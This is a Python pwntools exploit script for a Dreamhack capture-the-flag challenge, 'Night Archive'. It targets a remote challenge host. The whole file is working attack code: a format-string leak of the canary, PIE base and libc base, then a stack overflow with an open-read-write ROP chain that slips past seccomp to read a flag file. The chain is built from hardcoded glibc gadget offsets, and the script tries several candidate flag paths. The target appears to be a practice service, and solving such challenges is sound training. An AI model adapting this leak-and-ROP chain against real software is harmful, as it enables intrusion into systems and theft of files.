#!/usr/bin/env python3
# Night Archive - Dreamhack pwn (flag format SH{...})
# Self-contained remote exploit (no binary/libc files needed; offsets hardcoded
# for the provided glibc 2.41 build).
#
# Chain:
#   Stage1 format string -> leak canary / PIE base / libc base
#     printf(user, canary, pie+0x18d1, dlsym(RTLD_NEXT,"printf"))
#   Stage2 stack overflow (0x300 into 0x90 buf) -> ORW ROP
#   seccomp jail: openat(AT_FDCWD), read(fd 0/3), write(fd 1), exit*
import sys, re
from pwn import *

context.arch = 'amd64'
context.log_level = 'info'

HOST = 'host3.dreamhack.games'
PORT = 11555

# libc (glibc 2.41, BuildID 93f70d...) offsets
PRINTF_OFF  = 0x598c0
POP_RDI     = 0x2a145
POP_RSI     = 0x2baa9
POP_RDX_RBX = 0x8ede5
POP_RAX     = 0x43bc3
SYSCALL     = 0x8fc02   # syscall ; ret

CANDIDATE_PATHS = [
    '/flag', './flag', 'flag', '/flag.txt', './flag.txt', 'flag.txt',
    '/home/chall/flag', '/home/user/flag', '/app/flag', '/tmp/flag',
]

def pwn_once(flag_path, timeout=15):
    io = remote(HOST, PORT, timeout=timeout)
    try:
        io.recvuntil(b'Trace template:\n', timeout=timeout)
        io.sendline(b'%1$p|%2$p|%3$p')
        leak = io.recvline(timeout=timeout).strip().split(b'|')
        canary    = int(leak[0], 16)
        pie_base  = int(leak[1], 16) - 0x18d1
        libc_base = int(leak[2], 16) - PRINTF_OFF
        log.info('canary=%#x pie=%#x libc=%#x', canary, pie_base, libc_base)
        if pie_base & 0xfff or libc_base & 0xfff:
            raise ValueError('bad leak alignment')

        g = lambda o: libc_base + o
        path_addr = pie_base + 0x4800
        flag_buf  = pie_base + 0x4900
        fp = flag_path.encode()

        def rd(fd, buf, n):
            return (p64(g(POP_RAX))+p64(0)+p64(g(POP_RDI))+p64(fd)
                    +p64(g(POP_RSI))+p64(buf)+p64(g(POP_RDX_RBX))+p64(n)+p64(0)
                    +p64(g(SYSCALL)))
        def openat(path):
            return (p64(g(POP_RAX))+p64(257)+p64(g(POP_RDI))+p64(0xffffffffffffff9c)
                    +p64(g(POP_RSI))+p64(path)+p64(g(POP_RDX_RBX))+p64(0)+p64(0)
                    +p64(g(SYSCALL)))
        def wr(fd, buf, n):
            return (p64(g(POP_RAX))+p64(1)+p64(g(POP_RDI))+p64(fd)
                    +p64(g(POP_RSI))+p64(buf)+p64(g(POP_RDX_RBX))+p64(n)+p64(0)
                    +p64(g(SYSCALL)))

        rop  = rd(0, path_addr, len(fp)+1)
        rop += openat(path_addr)
        rop += rd(3, flag_buf, 0x100)
        rop += wr(1, flag_buf, 0x100)

        io.recvuntil(b'payload > ', timeout=timeout)
        payload = b'A'*0x88 + p64(canary) + p64(0) + rop
        assert len(payload) <= 0x300
        io.send(payload.ljust(0x300, b'\x90'))
        io.send(fp + b'\x00')

        data = io.recvall(timeout=6)
        return data
    finally:
        io.close()

def main():
    paths = [sys.argv[1]] if len(sys.argv) > 1 else CANDIDATE_PATHS
    for p in paths:
        log.info('=== trying flag path: %s ===', p)
        try:
            data = pwn_once(p)
        except Exception as e:
            log.warning('path %s failed: %r', p, e)
            continue
        m = re.search(rb'(SH|DH|FLAG|flag)\{[^}]*\}', data)
        if m:
            print('FLAG_FOUND ' + m.group().decode(errors='replace'))
            log.success('FLAG (%s): %s', p, m.group().decode(errors='replace'))
            return 0
        clean = data.strip(b'\x00\x90\n ')
        if clean:
            log.info('path %s raw: %r', p, clean[:160])
    log.failure('no flag; ensure the instance is running / adjust paths')
    return 1

if __name__ == '__main__':
    sys.exit(main())
